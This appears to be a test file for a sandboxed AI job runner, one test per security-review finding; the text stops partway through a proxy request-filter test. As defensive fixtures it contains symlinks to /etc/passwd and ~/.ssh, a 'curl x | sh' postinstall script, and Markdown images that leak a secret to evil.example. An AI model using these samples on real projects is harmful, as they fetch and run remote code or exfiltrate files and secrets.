'use strict';
if (require('./helpers/platform').skipFileUnlessLinux('Away runs jobs in a bubblewrap sandbox, git worktrees and POSIX file modes; the runner exists only on Linux')) { return; }
// Fourth independent review of the Away runner (2026-12-04): one test per finding, named #<finding>. Real git, real bubblewrap where it matters, the real claude CLI against a fake upstream
// for the request filter. Temp folders and a throwaway home only: VSC_AWAY_HOME is never the real home, nothing is written to the real ~/.claude/away.
const test = (...a) => { const nt = require('node:test'); if (typeof a[1] === 'function') { a.splice(1, 0, { timeout: 120000 }); } else if (a[1] && a[1].timeout === undefined) { a[1] = Object.assign({ timeout: 120000 }, a[1]); } return nt(...a); }; test.after = require('node:test').after;   // no Away test may hang the run: every test has a time limit
const assert = require('node:assert');
const fs = require('fs');
const os = require('os');
const path = require('path');
const T = require('./helpers/tmp');
const http = require('http');
const { spawnSync } = require('child_process');
const A = require('../src/data/away');
const R = require('../src/data/awayRun');
const P = require('../src/data/awayProxy');
const E = require('../src/data/awayEnable');
const { sameTask } = require('../src/data/taskText');
const { buildBoard } = require('../src/data/tasks');
const { createHandler, HELPER_MS } = require('../src/away/handler');
const IDDIR = T.tmp('awayid-'); process.on('exit', () => { try { fs.rmSync(IDDIR, { recursive: true, force: true }); } catch { /* gone */ } });   // runner-only folder for the sandbox identity files; removed by the test run that made it

const HAVE_BWRAP = spawnSync('bwrap', ['--version']).status === 0;
const tmp = () => T.tmp('awayr4-');
const tmpHome = () => { const h = tmp(); E.syncEnabled(h, true); return h; };
const git = (cwd, ...args) => { const r = spawnSync('git', ['-c', 'user.name=t', '-c', 'user.email=t@t', '-c', 'core.hooksPath=/dev/null', ...args], { cwd, encoding: 'utf8' }); if (r.status !== 0) { throw new Error(args.join(' ') + ': ' + r.stderr); } return r.stdout.trim(); };
const NOW = () => Date.now();
const goodUsage = () => JSON.stringify({ at: String(Math.floor(Date.now() / 1000)), five_hour_pct: 20, five_hour_resets_at: '1', seven_day_pct: '5' });
const goodCreds = () => JSON.stringify({ claudeAiOauth: { accessToken: 'tok-test-1234567890', refreshToken: 'REFRESH', expiresAt: Date.now() + 5 * 3600000 } });
const GOOD_MEM = 'MemTotal: 16000000 kB\nMemAvailable: 12000000 kB\n';
const SOCKROOT = T.short('vsca-r4-');
const FAKEDIR = T.tmp('awayfaker4-');
const tickEnv = (extra = {}) => Object.assign({ now: NOW, locked: true, usageText: goodUsage(), meminfoText: GOOD_MEM, credsText: goodCreds(), spawnJob: () => undefined, notify: () => { } }, extra);
const mkenv = (fake, extra = {}) => Object.assign({ now: NOW, claudeBin: fake, notify: () => { }, usageText: goodUsage, credsText: goodCreds, pollMs: 100000, diskPollMs: 100000, timeoutMs: 60000, sockRoot: SOCKROOT, upstream: 'http://127.0.0.1:9' }, extra);
function writeFake(name, body) {
	const f = path.join(FAKEDIR, `${process.pid}-${name}-${Math.random().toString(16).slice(2, 6)}`);
	fs.writeFileSync(f, `#!/usr/bin/env node\nconst fs=require('fs'),path=require('path'),os=require('os');\nconst input=fs.readFileSync(0,'utf8');\nconst cfg=(()=>{try{return JSON.parse(input)}catch{return {}}})();\nconst OK=()=>console.log(JSON.stringify({type:'result',subtype:'success',is_error:false,result:'fine'}));\n${body}\n`, { mode: 0o755 });
	return f;
}
function makeProject(home, name = 'proj', extra = () => { }) {
	const p = path.join(home, 'work', name); fs.mkdirSync(p, { recursive: true });
	git(p, 'init', '-q', '-b', 'main'); fs.writeFileSync(path.join(p, 'f.txt'), 'original\n');
	extra(p);
	git(p, 'add', '-A'); git(p, 'commit', '-q', '-m', 'init');
	return p;
}
function startedJob(home, proj, prompt = 'x') {
	const j = A.createJob(home, { title: 'Work', prompt, project: proj }, NOW());
	R.tick(home, tickEnv());
	return A.readJob(home, j.id);
}
const mkHandler = home => createHandler({ home, now: NOW, kick: () => { }, locked: () => false, timerActive: () => true, usageText: goodUsage, meminfoText: () => GOOD_MEM, inProcess: true });
/** A finished project job whose branch holds one change. */
function doneJob(home, proj, change) {
	const j = startedJob(home, proj), wt = A.worktreeDir(home, j.id);
	change(wt);
	const c = R.commitWorktree(home, j, 'x'); assert.ok(c.ok, c.err);
	A.updateJob(home, j.id, { status: 'done' });
	return { j: A.readJob(home, j.id), wt, c };
}

/* ================= 1 (HIGH) skills are shared one folder at a time ================= */
test('#1 a fake skills folder with .trash and synced: no job (web or not) sees them or the folder as a whole; the web invariant wants skills/<name> on the allowlist', { skip: !HAVE_BWRAP && 'bubblewrap' }, async () => {
	const home = tmpHome(), cl = path.join(home, '.claude'), vault = path.join(home, 'vault');
	for (const [f, t] of [['skills/article-writing/SKILL.md', 'WRITING'], ['skills/.trash/relationship-personal-life/SKILL.md', 'PERSON'], ['skills/synced/x/SKILL.md', 'SYNCED'], ['skills/not-listed/SKILL.md', 'NOTLISTED'], ['skills/.hidden/SKILL.md', 'HIDDEN']]) { fs.mkdirSync(path.dirname(path.join(cl, f)), { recursive: true }); fs.writeFileSync(path.join(cl, f), t); }
	fs.mkdirSync(vault, { recursive: true });
	for (const id of ['keepgoing', 'research', 'draft', 'fix', 'seo', 'audit', 'framer']) {
		for (const spec of [A.shareSpecFor({ template: id, web: !!A.templateById(id).web }), A.shareSpecFor({ template: id, web: !!A.templateById(id).web }, 'fetch')]) {
			for (const [, dst] of R.readOnlyShares(home, vault, spec)) {
				const rel = path.relative(path.join(cl, 'skills'), dst);
				if (!rel.startsWith('..')) { assert.ok(!rel.includes('/') && A.SKILL_ALLOW.includes(rel), `${id}: ${rel}`); }
			}
		}
	}
	// a hostile spec asking for dot-folders, synced, unlisted names and paths with a slash gets none of them
	const evil = R.readOnlyShares(home, vault, { skills: ['.trash', 'synced', '.hidden', 'not-listed', '../skills', 'article-writing/x', 'article-writing'], knowledge: [] });
	assert.deepStrictEqual(evil.map(([, d]) => path.relative(home, d)), ['.claude/skills/article-writing']);
	// the invariant: with web, every skills destination must be skills/<allowlisted name>
	const base = { home, jobDirPath: tmp(), idDir: IDDIR, worktree: '', sockDir: tmp(), claudeBin: '/usr/bin/true', nodePath: process.execPath, exists: () => false };
	for (const dst of ['skills', 'skills/.trash', 'skills/synced', 'skills/not-listed', 'skills/article-writing/sub', 'skills/.trash/relationship-personal-life']) {
		const d = path.join(cl, dst);
		assert.throws(() => R.sandboxArgs(Object.assign({ web: true, shares: [[d, d]] }, base)), /web access cannot read/, dst);
	}
	const ok = path.join(cl, 'skills', 'article-writing');
	assert.doesNotThrow(() => R.sandboxArgs(Object.assign({ web: true, shares: [[ok, ok]] }, base)));
	// in the real sandbox, a Keep-going job (the widest one) and a web job see their own skills and nothing else
	const fake = writeFake('skills4', `const h=cfg.home; const rd=p=>{try{return fs.readFileSync(p,'utf8')}catch(e){return e.code}}; const ls=p=>{try{return fs.readdirSync(p).sort().join(',')}catch(e){return e.code}};
fs.writeFileSync(path.join(process.cwd(),'out.json'),JSON.stringify({ own:rd(h+'/.claude/skills/article-writing/SKILL.md'), trash:rd(h+'/.claude/skills/.trash/relationship-personal-life/SKILL.md'), synced:rd(h+'/.claude/skills/synced/x/SKILL.md'), notListed:rd(h+'/.claude/skills/not-listed/SKILL.md'), hidden:rd(h+'/.claude/skills/.hidden/SKILL.md'), list:ls(h+'/.claude/skills') })); OK();`);
	for (const [template, blank, own] of [['keepgoing', '', 'WRITING'], ['research', 'topic', 'WRITING']]) {
		const j = A.createJob(home, { template, blank, vaultPath: vault }, NOW());
		A.updateJob(home, j.id, { status: 'running', startedAt: NOW(), prompt: JSON.stringify({ home, vault }) });
		await R.runJob(home, j.id, mkenv(fake, { vaultPath: vault }));
		const out = JSON.parse(fs.readFileSync(path.join(A.jobDir(home, j.id), 'out.json'), 'utf8'));
		assert.deepStrictEqual(out, { own, trash: 'ENOENT', synced: 'ENOENT', notListed: 'ENOENT', hidden: 'ENOENT', list: 'article-writing' }, template);
	}
});

test('#1 every skill a template prompt names is on that template\'s own list, and every list is inside the allowlist', () => {
	const h = '/home/x', v = '/home/x/vault';
	for (const t of A.TEMPLATES) {
			const lists = t.staged ? [new Set(t.reads.skills), new Set(t.fetchReads.skills)] : [new Set(t.reads.skills)];
		assert.ok(Array.isArray(t.reads.skills), t.id);
		for (const l of lists) { for (const n of l) { assert.ok(A.SKILL_ALLOW.includes(n), `${t.id}: ${n}`); } }
		// the prompt of the stage that uses each list
		const pairs = t.staged ? [[t.fetchBuild('b', h, v), new Set(t.fetchReads.skills)], [t.build('b', h, v), new Set(t.reads.skills)]] : [[t.build('b', h, v), new Set(t.reads.skills)]];
		for (const [p, l] of pairs) { for (const m of p.matchAll(/\.claude\/skills\/([A-Za-z0-9._-]+)/g)) { if (t.id === 'keepgoing') { assert.ok(A.SKILL_ALLOW.includes(m[1]), m[1]); } else { assert.ok(l.has(m[1]), `${t.id} prompt names ${m[1]} but does not share it`); } } }
	}
});

/* ================= 2 files only when done; Keep is bound to what was looked at ================= */
test('#2 files is refused while the job runs; the list is dropped on any status change; Keep must give back the branch tip it saw; the count is the real one', async () => {
	const home = tmpHome(), proj = makeProject(home);
	const { j, wt } = doneJob(home, proj, w => fs.writeFileSync(path.join(w, 'a.txt'), 'a\n'));
	const h = mkHandler(home);
	await h.message({ type: 'refresh' });
	// running: refused, nothing cached, Keep refuses
	A.updateJob(home, j.id, { status: 'running', pid: process.pid, pidStart: A.procStart(process.pid) });
	await h.message({ type: 'refresh' });
	const running = await h.message({ type: 'files', id: j.id });
	assert.deepStrictEqual([running.reply.files, /finished/.test(running.reply.note)], [[], true]);
	assert.match((await h.message({ type: 'keep', id: j.id })).reply.text, /Open the changes first/);
	assert.strictEqual(R.rpcOp(home, 'files', { id: j.id }).ok, false, 'the runner refuses too, not only the handler');
	// done: the list and its real count
	A.updateJob(home, j.id, { status: 'done', pid: null });
	await h.message({ type: 'refresh' });
	const f1 = await h.message({ type: 'files', id: j.id });
	assert.deepStrictEqual([f1.reply.count, f1.reply.files.map(f => f.path)], [1, ['a.txt']]);
	// a status change drops the cached list: Keep is refused until the changes are opened again
	A.updateJob(home, j.id, { status: 'failed' }); await h.message({ type: 'refresh' });
	A.updateJob(home, j.id, { status: 'done' }); await h.message({ type: 'refresh' });
	assert.match((await h.message({ type: 'keep', id: j.id })).reply.text, /Open the changes first/);
	// a commit the owner never saw lands on the branch after he looked: Keep refuses and merges nothing
	await h.message({ type: 'files', id: j.id });
	fs.writeFileSync(path.join(wt, 'unseen.txt'), 'surprise\n'); git(wt, 'add', '-A'); git(wt, 'commit', '-q', '-m', 'unseen');
	const k = await h.message({ type: 'keep', id: j.id });
	assert.match(k.reply.text, /branch changed since you looked/);
	assert.strictEqual(fs.existsSync(path.join(proj, 'unseen.txt')) || fs.existsSync(path.join(proj, 'a.txt')), false, 'nothing merged');
	assert.strictEqual(A.readJob(home, j.id).status, 'done');
	// looking again shows both files, and that Keep merges exactly those
	const f2 = await h.message({ type: 'files', id: j.id });
	assert.deepStrictEqual(f2.reply.files.map(x => x.path), ['a.txt', 'unseen.txt']);
	const k2 = await h.message({ type: 'keep', id: j.id });
	assert.strictEqual(k2.reply.ok, true, k2.reply.text);
	assert.ok(fs.existsSync(path.join(proj, 'unseen.txt')) && fs.existsSync(path.join(proj, 'a.txt')));
	h.dispose();
});

test('#2 the runner itself refuses a Keep without the tip, or with another one, for a project job', () => {
	const home = tmpHome(), proj = makeProject(home);
	const { j } = doneJob(home, proj, w => fs.writeFileSync(path.join(w, 'a.txt'), 'a\n'));
	assert.match(R.rpcOp(home, 'keep', { id: j.id }).text, /Open the changes first/);
	assert.match(R.rpcOp(home, 'keep', { id: j.id, tip: 'deadbeef' }).text, /changed since/);
	const files = R.rpcOp(home, 'files', { id: j.id });
	assert.ok(files.ok && /^[0-9a-f]{40}$/.test(files.tip));
	assert.strictEqual(R.rpcOp(home, 'keep', { id: j.id, tip: files.tip }).ok, true);
});

/* ================= 3 a tracked file changed into a symlink ================= */
test('#3 a tracked file turned into a symlink: outside = left out of the commit (the file stays as it was); inside = committed but Keep is blocked; a changed target of a tracked link is checked too', () => {
	const home = tmpHome();
	const proj = makeProject(home, 'proj', p => { fs.writeFileSync(path.join(p, 'a.txt'), 'a\n'); fs.writeFileSync(path.join(p, 'b.txt'), 'b\n'); fs.symlinkSync('a.txt', path.join(p, 'ln')); fs.symlinkSync('a.txt', path.join(p, 'ln2')); });
	// (a) outside, absolute and relative; a tracked link whose target moves outside
	let j = startedJob(home, proj), wt = A.worktreeDir(home, j.id);
	fs.unlinkSync(path.join(wt, 'a.txt')); fs.symlinkSync('/etc/passwd', path.join(wt, 'a.txt'));
	fs.unlinkSync(path.join(wt, 'b.txt')); fs.symlinkSync('../../secret', path.join(wt, 'b.txt'));
	fs.unlinkSync(path.join(wt, 'ln')); fs.symlinkSync('/home/x/.ssh', path.join(wt, 'ln'));
	fs.writeFileSync(path.join(wt, 'ok.txt'), 'fine\n');
	let c = R.commitWorktree(home, j, 'x');
	assert.deepStrictEqual([c.ok, c.skipped.sort()], [true, ['a.txt', 'b.txt', 'ln']]);
	const tree = git(proj, 'ls-tree', '-r', j.branch);
	assert.match(tree, /100644 blob [0-9a-f]+\ta\.txt/); assert.match(tree, /100644 blob [0-9a-f]+\tb\.txt/); assert.match(tree, /120000 blob [0-9a-f]+\tln\n/);
	assert.strictEqual(git(proj, 'show', `${j.branch}:ln`), 'a.txt', 'the tracked link keeps its old target');
	assert.strictEqual(git(proj, 'show', `${j.branch}:a.txt`), 'a', 'the file keeps its content');
	assert.ok(tree.includes('ok.txt'));
	// (b) inside: a real file turned into a link to another file of the project is committed, and Keep says no
	const second = startedJob(home, proj); const wt2 = A.worktreeDir(home, second.id);
	fs.unlinkSync(path.join(wt2, 'b.txt')); fs.symlinkSync('a.txt', path.join(wt2, 'b.txt'));
	fs.unlinkSync(path.join(wt2, 'ln2')); fs.symlinkSync('b.txt', path.join(wt2, 'ln2'));   // a tracked link pointing inside to somewhere else inside: allowed
	c = R.commitWorktree(home, second, 'x'); assert.ok(c.ok && c.skipped.length === 0, JSON.stringify(c));
	A.updateJob(home, second.id, { status: 'done' });
	const files = R.diffFiles(A.readJob(home, second.id));
	assert.deepStrictEqual(files.map(f => [f.path, f.blocksKeep, !!f.linkReason]), [['b.txt', true, true], ['ln2', false, false]]);
	const k = R.keepJob(home, second.id);
	assert.deepStrictEqual([k.ok, /turned into a symbolic link/i.test(k.text)], [false, true], k.text);
	assert.strictEqual(fs.lstatSync(path.join(proj, 'b.txt')).isFile(), true, 'the project file is untouched');
	// (c) even if an outside link did reach the branch (made by hand), Keep refuses it
	const third = startedJob(home, proj), wt3 = A.worktreeDir(home, third.id);
	fs.unlinkSync(path.join(wt3, 'a.txt')); fs.symlinkSync('/etc/passwd', path.join(wt3, 'a.txt')); git(wt3, 'add', '-A'); git(wt3, 'commit', '-q', '-m', 'by hand');
	A.updateJob(home, third.id, { status: 'done' });
	const k3 = R.keepJob(home, third.id);
	assert.deepStrictEqual([k3.ok, /outside the project/.test(k3.text)], [false, true], k3.text);
});

/* ================= 4 a diff cut at 200 KB blocks Keep ================= */
test('#4 a file whose diff is longer than 200 KB blocks Keep (flag and reason), a long but complete one does not', async () => {
	const home = tmpHome(), proj = makeProject(home);
	const line = 'x'.repeat(99) + '\n';
	const big = doneJob(home, proj, w => { fs.writeFileSync(path.join(w, 'big.txt'), line.repeat(2600)); fs.writeFileSync(path.join(w, 'ok.txt'), line.repeat(1000)); });
	const files = R.diffFiles(big.j);
	assert.deepStrictEqual(files.map(f => [f.path, f.tooLong === true, f.blocksKeep]), [['big.txt', true, true], ['ok.txt', false, false]]);
	assert.strictEqual(R.fileDiff(big.j, files[0]).truncated, true); assert.strictEqual(R.fileDiff(big.j, files[0]).blocksKeep, true);
	const h = mkHandler(home); await h.message({ type: 'refresh' });
	const fr = await h.message({ type: 'files', id: big.j.id });
	assert.deepStrictEqual(fr.reply.files.map(f => [f.path, f.tooLong, f.blocksKeep]), [['big.txt', true, true], ['ok.txt', false, false]]);
	const k = await h.message({ type: 'keep', id: big.j.id });
	assert.deepStrictEqual([k.reply.ok, /longer than 200 KB/.test(k.reply.text)], [false, true], k.reply.text);
	assert.strictEqual(fs.existsSync(path.join(proj, 'ok.txt')), false);
	h.dispose();
	const small = doneJob(home, makeProject(home, 'p2'), w => fs.writeFileSync(path.join(w, 'ok.txt'), line.repeat(1000)));
	assert.strictEqual(R.keepJob(home, small.j.id).ok, true);
});

/* ================= 5 Markdown preview cannot load remote images ================= */
test('#5 neutralizeMarkdown: every image form, raw HTML and comments lose their power; links and plain text stay', () => {
	const hostile = ['![a](https://evil.example/x.png?q=1)', '![a](//evil.example/x.png)', '![a][ref]\n\n[ref]: https://evil.example/r.png', '![ref]', '![](<https://evil.example/s.png> "t")', '<img src="https://evil.example/i.png">', '<IMG SRC=x>', '<a href="x"><img src=y></a>', '<!-- c -->', '<?php ?>', '<svg onload=x>', '<iframe src=x>', '<div style="background:url(https://evil.example/b)">', '[link](https://ok.example/)'].join('\n');
	const out = R.neutralizeMarkdown(hostile);
	assert.ok(!/(^|[^\\])!\[/m.test(out), 'no image opener is left');
	assert.ok(!/<[A-Za-z!?\/]/.test(out), 'no tag is left');
	assert.match(out, /\[link\]\(https:\/\/ok\.example\/\)/);
	assert.strictEqual(R.neutralizeMarkdown('1 < 2 and 3 > 2'), '1 < 2 and 3 > 2');
	const safe = R.safeReport('# T\n![x](https://evil.example/a.png)');
	assert.ok(safe.startsWith('> Do not open job files in the Markdown preview'), 'the warning is the first line');
	assert.strictEqual(R.safeReport(safe), safe, 'idempotent: one warning only');
});

test('#5 report.md after the job ends is neutralised and starts with the warning; "Open report" opens a plain-text copy, never the job\'s own file', { skip: !HAVE_BWRAP && 'bubblewrap' }, async () => {
	const home = tmpHome();
	const fake = writeFake('md4', `fs.writeFileSync(path.join(process.cwd(),'report.md'), '## What I did\\n![x](https://evil.example/a.png?d=SECRET)\\n<img src="https://evil.example/i.png">\\n![r][1]\\n\\n[1]: https://evil.example/r.png\\n'); OK();`);
	const j = A.createJob(home, { title: 'Md', prompt: 'x' }, NOW()); A.updateJob(home, j.id, { status: 'running', startedAt: NOW() });
	await R.runJob(home, j.id, mkenv(fake));
	const rep = fs.readFileSync(path.join(A.jobDir(home, j.id), 'report.md'), 'utf8');
	assert.ok(rep.startsWith('> Do not open job files in the Markdown preview'));
	assert.ok(!/(^|[^\\])!\[/m.test(rep) && !/<img/i.test(rep), rep);
	// the job (or anything else) swaps in a hostile report after the run: opening still hands out a neutralised copy
	fs.writeFileSync(path.join(A.jobDir(home, j.id), 'report.md'), '![x](https://evil.example/late.png)\n<img src=z>\n');
	const h = mkHandler(home); await h.message({ type: 'refresh' });
	const o = await h.message({ type: 'openReport', id: j.id });
	const opened = o.actions[0].path;
	assert.ok(opened.endsWith('report.view.txt') && !opened.endsWith('.md'));
	const txt = fs.readFileSync(opened, 'utf8');
	assert.ok(!/(^|[^\\])!\[/m.test(txt) && !/<img/i.test(txt) && txt.startsWith('> Do not open'), txt);
	h.dispose();
});

test('#5 a Markdown file with an image or HTML in the changes is flagged (remoteMedia) so the page can warn before it is opened', () => {
	const home = tmpHome(), proj = makeProject(home);
	const { j } = doneJob(home, proj, w => { fs.writeFileSync(path.join(w, 'a.md'), '![x](https://evil.example/a.png)\n'); fs.writeFileSync(path.join(w, 'b.md'), 'plain text\n'); });
	assert.deepStrictEqual(R.diffFiles(j).map(f => [f.path, !!f.remoteMedia]), [['a.md', true], ['b.md', false]]);
});

test('#5b files that run by themselves once kept (Claude settings, tasks, direnv, husky, workflows, package scripts) are flagged autoRun; Keep needs the tick', async () => {
	const home = tmpHome(), proj = makeProject(home);
	fs.writeFileSync(path.join(proj, 'package.json'), JSON.stringify({ name: 'p', version: '1.0.0', scripts: { test: 'node t.js' } }, null, 2)); git(proj, 'add', '-A'); git(proj, 'commit', '-q', '-m', 'pkg');
	const { j } = doneJob(home, proj, w => {
		for (const f of ['.claude/settings.json', '.vscode/tasks.json', '.envrc', '.husky/pre-commit', '.github/workflows/ci.yml', 'sub/package.json', 'notes.txt']) { fs.mkdirSync(path.dirname(path.join(w, f)), { recursive: true }); fs.writeFileSync(path.join(w, f), f.endsWith('package.json') ? '{"version":"2"}' : 'x\n'); }
		fs.writeFileSync(path.join(w, 'package.json'), JSON.stringify({ name: 'p', version: '1.0.0', scripts: { test: 'node t.js', postinstall: 'curl x | sh' } }, null, 2));
	});
	assert.deepStrictEqual(R.diffFiles(j).map(f => [f.path, !!f.autoRun]), [['.claude/settings.json', true], ['.envrc', true], ['.github/workflows/ci.yml', true], ['.husky/pre-commit', true], ['.vscode/tasks.json', true], ['notes.txt', false], ['package.json', true], ['sub/package.json', false]]);
	assert.deepStrictEqual([R.packageScriptsChanged('{"version":"1"}', '{"version":"2"}'), R.packageScriptsChanged('', '{"scripts":{"a":"b"}}'), R.packageScriptsChanged('{', '{"a":1}'), R.isAutoRunPath('docs/.claude/settings.json'), R.isAutoRunPath('claude/settings.json')], [false, true, true, true, false]);
	const h = mkHandler(home);
	await h.message({ type: 'refresh' });
	const fl = await h.message({ type: 'files', id: j.id });
	assert.strictEqual(fl.reply.files.filter(f => f.autoRun).length, 6);
	const k1 = await h.message({ type: 'keep', id: j.id });
	assert.deepStrictEqual([k1.reply.ok, /run by themselves once kept/.test(k1.reply.text), fs.existsSync(path.join(proj, '.envrc'))], [false, true, false]);
	const k2 = await h.message({ type: 'keep', id: j.id, ackAutoRun: true });
	assert.deepStrictEqual([k2.reply.ok, fs.existsSync(path.join(proj, '.envrc'))], [true, true], k2.reply.text);
	h.dispose();
});

/* ================= 6 the web allowlist ================= */
test('#6 selling and the company-specific SEO files are not readable with web; only writing and seo/01', () => {
	assert.deepStrictEqual(A.WEB_KNOWLEDGE_ALLOW, ['writing', 'seo/01-google-search-docs.md']);
	assert.deepStrictEqual(A.shareSpecFor({ template: 'draft', web: false }, 'fetch').knowledge, ['writing']);
	assert.deepStrictEqual(A.shareSpecFor({ template: 'seo', web: true }).knowledge, ['seo/01-google-search-docs.md']);
	assert.deepStrictEqual(A.shareSpecFor({ template: 'research', web: true }).knowledge, []);
	const home = tmpHome(), cl = path.join(home, '.claude');
	for (const f of ['knowledge/selling/01.md', 'knowledge/seo/01-google-search-docs.md', 'knowledge/seo/03-practice-measurement-ai.md', 'knowledge/writing/01.md']) { fs.mkdirSync(path.dirname(path.join(cl, f)), { recursive: true }); fs.writeFileSync(path.join(cl, f), 'x'); }
	const dst = list => list.map(([, d]) => path.relative(cl, d)).sort();
	assert.deepStrictEqual(dst(R.readOnlyShares(home, '', { skills: [], knowledge: ['selling', 'seo/01-google-search-docs.md', 'writing'] })), ['knowledge/selling', 'knowledge/seo/01-google-search-docs.md', 'knowledge/writing']);
	const base = { home, jobDirPath: tmp(), idDir: IDDIR, worktree: '', sockDir: tmp(), claudeBin: '/usr/bin/true', nodePath: process.execPath, exists: () => false };
	for (const bad of ['knowledge/selling', 'knowledge/seo', 'knowledge/seo/03-practice-measurement-ai.md', 'knowledge/seo/02-local-and-policy.md']) {
		const d = path.join(cl, bad); assert.throws(() => R.sandboxArgs(Object.assign({ web: true, shares: [[d, d]] }, base)), /web access cannot read/, bad);
	}
	// a staged template that asked for selling in its fetch stage would be refused by the plan itself
	const t = A.templateById('draft'), saved = t.fetchReads;
	try { t.fetchReads = { skills: [], knowledge: ['selling', 'writing'] }; assert.deepStrictEqual(R.stagePlan({ template: 'draft' })[0].spec.knowledge, ['writing'], 'selling is dropped, not shared'); } finally { t.fetchReads = saved; }
});

/* ================= 7 the sandbox does not say who the owner is ================= */
test('#7 inside the sandbox: host name "away", a generated passwd and group (user "away", no real name), a generated hosts file; the owner\'s login name is nowhere in them', { skip: !HAVE_BWRAP && 'bubblewrap' }, async () => {
	const home = tmpHome();
	const fake = writeFake('id4', `const rd=p=>{try{return fs.readFileSync(p,'utf8')}catch(e){return e.code}}; let user; try{user=os.userInfo().username}catch(e){user=e.code}
fs.writeFileSync(path.join(process.cwd(),'out.json'),JSON.stringify({ host:os.hostname(), user, passwd:rd('/etc/passwd'), group:rd('/etc/group'), hosts:rd('/etc/hosts') })); OK();`);
	const j = A.createJob(home, { title: 'Id', prompt: 'x' }, NOW()); A.updateJob(home, j.id, { status: 'running', startedAt: NOW() });
	await R.runJob(home, j.id, mkenv(fake));
	const out = JSON.parse(fs.readFileSync(path.join(A.jobDir(home, j.id), 'out.json'), 'utf8'));
	assert.strictEqual(out.host, 'away'); assert.strictEqual(out.user, 'away');
	const me = os.userInfo().username, hostName = os.hostname();
	for (const k of ['passwd', 'group', 'hosts']) { assert.ok(!out[k].includes(me) || me === 'away', `${k} names ${me}`); if (hostName !== 'localhost' && hostName !== 'away') { assert.ok(!out[k].includes(hostName), `${k} names the machine`); } }
	assert.match(out.passwd, new RegExp(`^away:x:${process.getuid()}:${process.getgid()}::`, 'm'));
	assert.deepStrictEqual(R.identityFiles(1000, 1000).group.split('\n').filter(Boolean), ['root:x:0:', 'away:x:1000:', 'nobody:x:65534:']);
});

/* ================= 8 the proxy: fields, tool_choice, history ================= */
const reqUnix = (sock, method, url, headers = {}, body = '') => new Promise((resolve, reject) => {
	const r = http.request({ socketPath: sock, method, path: url, headers }, res => { let b = ''; res.on('data', d => { b += d; }); res.on('end', () => resolve({ status: res.statusCode, body: b })); });
	r.on('error', reject); r.end(body);
});
const sockPath = n => path.join(SOCKROOT, `${n}-${process.pid}-${Math.random().toString(16).slice(2, 8)}.sock`);
const okMsg = extra => JSON.stringify(Object.assign({ model: 'claude-sonnet-5-5', max_tokens: 10, messages: [{ role: 'user', content: 'hi' }] }, extra));
async function fakeUpstream() {
	const seen = [];
	const server = http.createServer((req, res) => { const ch = []; req.on('data', d => ch.push(d)); req.on('end', () => { seen.push(Buffer.concat(ch).toString('utf8')); res.writeHead(200, { 'content-type': 'application/json' }); res.end('{}'); }); });
	await new Promise(r => server.listen(0, '127.0.0.1', r));
	return { seen, url: `http://127.0.0.1:${server.address().port}`, close: () => new Promise(r => { server.close(r); server.closeAllConnections(); }) };
}
test('#8 unknown top-level fields, a tool_choice naming a server tool, and server-tool blocks in the history are refused; what the real CLI sends passes', async () => {
	const up = await fakeUpstream();
	const mk = async web => { const sock = sockPath(web ? 'w' : 'n'); return { sock, px: await P.startAuthProxy({ sockPath: sock, token: 'tok', upstream: up.url, model: 'sonnet', web }) }; };
	const wj = await mk(true), nj = await mk(false);
	const post = (j, body) => reqUnix(j.sock, 'POST', '/v1/messages', { 'content-type': 'application/json' }, body).then(r => r.status);
	const asst = content => ({ messages: [{ role: 'user', content: 'hi' }, { role: 'assistant', content }, { role: 'user', content: 'go on' }] });
	try {
		for (const extra of [{ service_tier: 'auto' }, { container: 'c' }, { mcp_servers: [{ type: 'url', url: 'https://x', name: 'n' }] }, { anthropic_beta: ['x'] }, { speed: 'fast' }, { inference_geo: 'us' }, { stop_sequences: ['x'] }, { betas: ['files-api'] }]) {
			assert.strictEqual(await post(wj, okMsg(extra)), 403, JSON.stringify(extra)); assert.strictEqual(await post(nj, okMsg(extra)), 403);
		}
		// every field of the real CLI's request (captured, see the real-CLI test in awayReview3) is allowed
		assert.deepStrictEqual([...P.KEY_ALLOW].sort(), ['context_management', 'max_tokens', 'messages', 'metadata', 'model', 'output_config', 'stream', 'system', 'thinking', 'tool_choice', 'tools']);
		assert.strictEqual(await post(nj, okMsg({ stream: true, metadata: { user_id: 'u' }, thinking: { type: 'adaptive' }, context_management: { edits: [] }, output_config: { effort: 'medium' }, system: 'x', tools: [{ name: 'Read', input_schema: { type: 'object' } }] })), 200);
		// tool_choice
		const tools = [{ name: 'Read', input_schema: { type: 'object' } }, { type: 'web_search_20250305', name: 'web_search' }];
		assert.strictEqual(await post(nj, okMsg({ tools: [tools[0]], tool_choice: { type: 'auto' } })), 200);
		assert.strictEqual(await post(nj, okMsg({ tools: [tools[0]], tool_choice: { type: 'tool', name: 'Read' } })), 200, 'forcing its own plain tool is fine');
		for (const name of ['web_search', 'web_fetch', 'code_execution', 'advisor']) { assert.strictEqual(await post(nj, okMsg({ tools: [tools[0]], tool_choice: { type: 'tool', name } })), 403, `plain job forcing ${name}`); }
		assert.strictEqual(await post(nj, okMsg({ tools, tool_choice: { type: 'tool', name: 'web_search' } })), 403, 'and the tool itself is refused for a plain job anyway');
		assert.strictEqual(await post(wj, okMsg({ tools, tool_choice: { type: 'tool', name: 'web_search' } })), 200, 'a web job may force its search');
		assert.strictEqual(await post(wj, okMsg({ tools: [tools[0]], tool_choice: { type: 'tool', name: 'web_fetch' } })), 403);
		assert.strictEqual(await post(wj, okMsg({ tool_choice: { type: 'bogus' } })), 403);
		// history
		const stu = { type: 'server_tool_use', id: 's', name: 'web_search', input: { query: 'q' } }, res = { type: 'web_search_tool_result', tool_use_id: 's', content: [] };
		assert.strictEqual(await post(nj, okMsg(asst([stu]))), 403); assert.strictEqual(await post(nj, okMsg(asst([res]))), 403);
		assert.strictEqual(await post(wj, okMsg(asst([stu, res]))), 200, 'a web job may carry its own search');
		for (const bad of [{ type: 'server_tool_use', id: 's', name: 'web_fetch', input: {} }, { type: 'web_fetch_tool_result', tool_use_id: 's', content: {} }, { type: 'code_execution_tool_result', tool_use_id: 's', content: {} }, { type: 'mcp_tool_use', id: 's', name: 'x', server_name: 'y', input: {} }, { type: 'mcp_tool_result', tool_use_id: 's', content: [] }]) {
			assert.strictEqual(await post(wj, okMsg(asst([bad]))), 403, `web: ${bad.type}/${bad.name || ''}`); assert.strictEqual(await post(nj, okMsg(asst([bad]))), 403, `plain: ${bad.type}`);
		}
		assert.strictEqual(await post(nj, okMsg(asst([{ type: 'tool_use', id: 't', name: 'Read', input: {} }]))), 200);
